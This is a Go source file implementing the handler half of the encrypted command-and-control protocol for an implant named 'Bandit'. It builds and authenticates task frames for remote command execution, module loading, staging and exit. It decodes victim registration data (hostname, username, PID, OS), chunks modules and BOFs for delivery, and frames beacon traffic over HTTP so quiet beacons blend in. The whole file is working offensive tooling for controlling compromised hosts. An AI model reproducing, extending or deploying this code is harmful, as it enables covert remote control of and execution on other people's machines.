package bandit

import (
	"encoding/base64"
	"encoding/json"
	"errors"
	"fmt"

	"golang.org/x/crypto/chacha20poly1305"
)

// Wire v1. The contract is documented once, in bandit-src/core/bandit.h, and
// this file is the handler half of it. Header sizes are asserted against the C
// macros by TestWireHeaderSizesMatchTheHeader.
const (
	WireVer   = 1
	UpHdrLen  = 26
	DownHdrLn = 50
	TagLen    = 16
	TokenLen  = 32

	KindREG    = 0x01
	KindPOLL   = 0x02
	KindRESULT = 0x03
	KindTASK   = 0x11
	KindNOP    = 0x12
)

// Task opcodes.
const (
	OpExec    = 1
	OpModLoad = 2
	OpModRun  = 3
	OpSleep   = 4
	OpExit    = 5
	OpStageUp = 6
)

// Result status codes.
const (
	StatusOK     = 0
	StatusErr    = 1
	StatusNoImpl = 2
)

// ErrAuth means the frame did not authenticate. It is deliberately the same
// error for a bad tag, a wrong agent and a short frame: a handler that reports
// which one it was hands a probing oracle to anyone who can reach it.
var ErrAuth = errors.New("bandit: frame did not authenticate")

var zeroNonce [chacha20poly1305.NonceSize]byte

func seal(key [32]byte, aad, pt []byte) ([]byte, error) {
	a, err := chacha20poly1305.New(key[:])
	if err != nil {
		return nil, err
	}
	return a.Seal(nil, zeroNonce[:], pt, aad), nil
}

func open(key [32]byte, aad, ct []byte) ([]byte, error) {
	a, err := chacha20poly1305.New(key[:])
	if err != nil {
		return nil, err
	}
	pt, err := a.Open(nil, zeroNonce[:], ct, aad)
	if err != nil {
		return nil, ErrAuth
	}
	return pt, nil
}

// UpFrame is a decoded agent-to-handler frame.
type UpFrame struct {
	Kind    byte
	AgentID [16]byte
	Ctr     uint64
	Body    []byte
}

// SealUp builds an agent-to-handler frame. The handler only needs this for
// tests and for the loopback self-check; a real Bandit builds it in C.
func SealUp(regKey [32]byte, agentID [16]byte, kind byte, ctr uint64, body []byte) ([]byte, error) {
	f := make([]byte, UpHdrLen)
	f[0] = WireVer
	f[1] = kind
	copy(f[2:18], agentID[:])
	putU64(f[18:26], ctr)
	ct, err := seal(UpKey(regKey, ctr), f[:UpHdrLen], body)
	if err != nil {
		return nil, err
	}
	return append(f, ct...), nil
}

// OpenUp verifies and decodes an agent-to-handler frame.
func OpenUp(regKey [32]byte, frame []byte) (*UpFrame, error) {
	if len(frame) < UpHdrLen+TagLen {
		return nil, ErrAuth
	}
	if frame[0] != WireVer {
		return nil, ErrAuth
	}
	up := &UpFrame{Kind: frame[1], Ctr: getU64(frame[18:26])}
	copy(up.AgentID[:], frame[2:18])
	body, err := open(UpKey(regKey, up.Ctr), frame[:UpHdrLen], frame[UpHdrLen:])
	if err != nil {
		return nil, err
	}
	up.Body = body
	return up, nil
}

// SealTask builds a handler-to-agent TASK frame. `token` must be the chain's
// next token — the implant's authority check is the only thing standing between
// this plane and unauthenticated RCE, so a caller that invents a token produces
// a frame the implant silently drops.
func SealTask(token [32]byte, agentID [16]byte, body []byte) ([]byte, error) {
	f := make([]byte, DownHdrLn)
	f[0] = WireVer
	f[1] = KindTASK
	copy(f[2:18], agentID[:])
	copy(f[18:50], token[:])
	ct, err := seal(DownKey(token), f[:DownHdrLn], body)
	if err != nil {
		return nil, err
	}
	return append(f, ct...), nil
}

// OpenTask is the implant's side, in Go, so the C implementation can be
// differentially tested against it.
func OpenTask(head [32]byte, agentID [16]byte, frame []byte) (newHead [32]byte, body []byte, err error) {
	if len(frame) < DownHdrLn+TagLen || frame[0] != WireVer || frame[1] != KindTASK {
		return head, nil, ErrAuth
	}
	var gotID [16]byte
	copy(gotID[:], frame[2:18])
	if gotID != agentID {
		return head, nil, ErrAuth
	}
	var token [32]byte
	copy(token[:], frame[18:50])
	if _, verr := VerifyAdvance(head, token); verr != nil {
		return head, nil, ErrAuth
	}
	body, err = open(DownKey(token), frame[:DownHdrLn], frame[DownHdrLn:])
	if err != nil {
		return head, nil, err
	}
	return token, body, nil
}

// ---------------------------------------------------------------------------
// bodies
// ---------------------------------------------------------------------------

// MaxArg is the task argument cap. arg_len is a u16 on the wire and the
// implant's body buffer is 16 KiB, so the wire field is the tighter bound.
const MaxArg = 0xFFFF

// EncodeTask builds a task body: task_id | op | arg_len | arg.
func EncodeTask(taskID uint32, op byte, arg []byte) ([]byte, error) {
	if len(arg) > MaxArg {
		return nil, fmt.Errorf("bandit: task arg is %d bytes, max %d", len(arg), MaxArg)
	}
	b := make([]byte, 7+len(arg))
	putU32(b, taskID)
	b[4] = op
	putU16(b[5:], uint16(len(arg)))
	copy(b[7:], arg)
	return b, nil
}

// Result is a decoded result body.
type Result struct {
	TaskID uint32
	Status byte
	Data   []byte
}

// DecodeResult parses a result body.
func DecodeResult(b []byte) (*Result, error) {
	if len(b) < 9 {
		return nil, fmt.Errorf("bandit: result body is %d bytes, want >= 9", len(b))
	}
	n := int(getU32(b[5:]))
	if 9+n > len(b) {
		return nil, fmt.Errorf("bandit: result declares %d bytes, frame holds %d", n, len(b)-9)
	}
	return &Result{TaskID: getU32(b), Status: b[4], Data: b[9 : 9+n]}, nil
}

// StatusText renders a status for the console.
func StatusText(s byte) string {
	switch s {
	case StatusOK:
		return "ok"
	case StatusErr:
		return "error"
	case StatusNoImpl:
		return "not implemented"
	}
	return fmt.Sprintf("status %d", s)
}

// Registration is a decoded REG body.
type Registration struct {
	OS       string
	Arch     string
	PID      uint32
	Hostname string
	Username string
}

// DecodeRegistration parses a REG body.
func DecodeRegistration(b []byte) (*Registration, error) {
	if len(b) < 7 {
		return nil, fmt.Errorf("bandit: reg body is %d bytes, want >= 7", len(b))
	}
	r := &Registration{PID: getU32(b[2:])}
	switch b[0] {
	case 1:
		r.OS = "windows"
	case 2:
		r.OS = "linux"
	default:
		r.OS = fmt.Sprintf("os-%d", b[0])
	}
	switch b[1] {
	case 1:
		r.Arch = "x64"
	case 2:
		r.Arch = "arm64"
	default:
		r.Arch = fmt.Sprintf("arch-%d", b[1])
	}
	p := 6
	hl := int(b[p])
	p++
	if p+hl > len(b) {
		return nil, fmt.Errorf("bandit: reg hostname length overruns the body")
	}
	r.Hostname = string(b[p : p+hl])
	p += hl
	if p >= len(b) {
		return r, nil
	}
	ul := int(b[p])
	p++
	if p+ul > len(b) {
		return nil, fmt.Errorf("bandit: reg username length overruns the body")
	}
	r.Username = string(b[p : p+ul])
	return r, nil
}

// EncodeModChunk builds a BOP_MODLOAD argument: id | index | total | chunk.
// The 20-byte header is deliberately the same shape as pkg/bof/fragment.go's,
// which was written for this job and has never had a caller.
func EncodeModChunk(id [16]byte, index, total uint16, chunk []byte) []byte {
	b := make([]byte, 20+len(chunk))
	copy(b, id[:])
	putU16(b[16:], index)
	putU16(b[18:], total)
	copy(b[20:], chunk)
	return b
}

// ModChunkMax is the payload bytes per MODLOAD task. It leaves room for the
// 20-byte chunk header inside a 3072-byte fragment, matching
// pkg/bof/fragment.go's FragmentMaxSize so a module and a BOF are chunked the
// same way.
const ModChunkMax = 3072 - 20

// SplitModule chunks a module blob into MODLOAD arguments.
func SplitModule(id [16]byte, blob []byte) [][]byte {
	if len(blob) == 0 {
		return nil
	}
	total := (len(blob) + ModChunkMax - 1) / ModChunkMax
	out := make([][]byte, 0, total)
	for i := 0; i < total; i++ {
		lo := i * ModChunkMax
		hi := lo + ModChunkMax
		if hi > len(blob) {
			hi = len(blob)
		}
		out = append(out, EncodeModChunk(id, uint16(i), uint16(total), blob[lo:hi]))
	}
	return out
}

// ---------------------------------------------------------------------------
// HTTP plane framing — the pkg/polling JSON+base64 shape
// ---------------------------------------------------------------------------

type httpUp struct {
	ID   string `json:"id"`
	Data string `json:"data"`
}

type httpTask struct {
	ID   string `json:"id"`
	Data string `json:"data"`
}

type httpDown struct {
	Tasks []httpTask `json:"tasks,omitempty"`
}

// ParseHTTPUp decodes the JSON body a Bandit POSTs over the HTTP plane and
// returns the agent id (hex) and the raw frame.
func ParseHTTPUp(body []byte) (agentHex string, frame []byte, err error) {
	var u httpUp
	if err := json.Unmarshal(body, &u); err != nil {
		return "", nil, fmt.Errorf("bandit: http body: %w", err)
	}
	if u.ID == "" {
		return "", nil, fmt.Errorf("bandit: http body carries no agent id")
	}
	if u.Data == "" {
		return u.ID, nil, nil
	}
	frame, err = base64.StdEncoding.DecodeString(u.Data)
	if err != nil {
		return u.ID, nil, fmt.Errorf("bandit: http data: %w", err)
	}
	return u.ID, frame, nil
}

// RenderHTTPDown wraps a DOWN frame as the JSON reply the implant reads. A nil
// frame renders an empty task list, which is what a quiet beacon must look
// like: the same shape, not a different status code.
func RenderHTTPDown(taskID string, frame []byte) ([]byte, error) {
	var d httpDown
	if frame != nil {
		d.Tasks = []httpTask{{ID: taskID, Data: base64.StdEncoding.EncodeToString(frame)}}
	}
	return json.Marshal(d)
}
